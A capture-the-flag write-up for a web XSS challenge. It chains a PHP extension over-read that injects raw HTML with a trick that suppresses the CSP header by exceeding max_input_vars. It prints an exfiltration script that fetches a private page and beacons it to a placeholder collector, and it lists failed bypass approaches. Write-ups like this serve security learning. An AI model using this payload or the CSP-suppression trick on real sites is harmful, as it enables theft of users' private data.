# XDD — Writeup (Archive)

- **Competition:** No Hack No CTF 2026 · Category `whale120` · Web (XSS) · 500 pts · Tier T3
- **Flag:** `NHNC{can_u_imagine_such_a_chain_for_xss_lol}`
- **Remote:** instancer at `nhnc-whale.whale-tw.com` spawns a per-team **web** instance (`:8080`) + a **review-bot** instance (`:8081`). In the winning run: web `http://nhnc2.whale-tw.com:10005/`, review `:10023/`.
- **Handout:** `dist.zip` — the `folio` PHP extension (`folio.so`) + the web app + docker.

## Goal
The flag is the review bot's private, same-origin `GET /archive/receipt` (CORS-blocked to the attacker; readable only by the review bot). The solve is a **CSP-bypassing XSS** landed in a note the review bot renders, which fetches `/archive/receipt` and exfiltrates it to an attacker collector (`/drop.php`).

## Primitive 1 — `folio.so` raw over-read carrier (attacker-controlled raw HTML in the page)
`folio_frame()` in the PHP extension has a returned-string length over-read: the returned `name` is `emalloc`'d with the *original* input length while the escape writer can emit more bytes. A binary `name` beginning with four apostrophes plus a little-endian length overwrites the adjacent returned `memo` `zend_string` header with a controlled `len`:

```
name = b"''''" + p16(0x1800),  memo = b""     # empty memo => name & memo share the tiny Zend MM size class
```

With `carry=` set to raw HTML, the oversized `memo` echo leaks **attacker-controlled raw bytes into the page body** — i.e. real DOM injection (`</section><script>…</script>`), not escaped text. This is the injection carrier.

## The wall — strict per-response CSP
Normally `src/common.php` sets a strict `Content-Security-Policy: script-src 'nonce-<random>'`, so an injected `<script>` won't execute without the live per-response nonce. A very long dead-end campaign (17+ lanes: nonce leak/groom/write, DOM clobbering, declarative-fetch, srcdoc/data: CSP inheritance, CSS gadgets, input-parser confusion, native reserve/pointer forging) confirmed there is **no trusted JS on the page** and the nonce could not be leaked/groomed into an emittable `<script nonce=LIVE>` within reach.

## Primitive 2 (the winning chain) — kill the CSP entirely via `max_input_vars`
The decisive insight: **don't defeat the CSP — prevent it from ever being sent.** PHP's `max_input_vars` defaults to 1000. Sending a POST/GET with **>1000 input variables** makes PHP emit:

```
Warning: PHP Request Startup: Input variables exceeded 1000 …
Warning: Cannot modify header information - headers already sent in /var/www/html/src/common.php on line 17/18
```

Those startup warnings are flushed to the body **before** `common.php` runs its `header('Content-Security-Policy: …')` call — so the header is rejected ("headers already sent") and the response carries **no CSP at all** (`csp: ""` observed). With CSP gone, the raw-carry-injected `<script>` executes **with no nonce required**.

## Full chain
1. Fire a request with **>1000 input vars** → CSP is never set on the response.
2. Via the `folio` raw over-read carrier, inject a plain `<script>` into the note body:
   ```html
   <script>fetch('/archive/receipt').then(r=>r.text()).then(f=>navigator.sendBeacon('//COLLECTOR/',f))</script>
   ```
3. Submit the note URL to the review bot → the bot renders it, the (now unrestricted) script runs, reads the private `/archive/receipt`, and beacons the receipt (the flag) to the attacker collector.

## Verification
Captured live against the instancer with a **fire + independent verify**, each exfil round-tripping a fresh caller nonce alongside the flag (`COD112_first_<ts>:FLAG`, `COD112_verify_<ts>:FLAG`), review_status=200 — the flag is the review bot's private receipt, not a local placeholder. **Operator-confirmed accepted.**

`NHNC{can_u_imagine_such_a_chain_for_xss_lol}` — "can u imagine such a chain for xss lol".

## Dead ends (documented)
- Escaped-`name` write toward the nonce: reach-limited (≤3,120-byte write ceiling vs ~7.6 KiB nonce distance) and a 25-byte NUL+header over-read barrier.
- Empty/`len=0` nonce does not execute (`<script nonce=''>` rejected by the reviewer's Chromium/Firefox).
- DOM clobbering: viable markup/global primitive, but the page has **no** trusted JS consumer.
- No-script declarative fetch (`preload as=fetch`, `meta refresh`): request-only, no body-readable exfil.
- CSS/srcdoc/data:/inert-container/data-block lanes: no nonce-free execution.
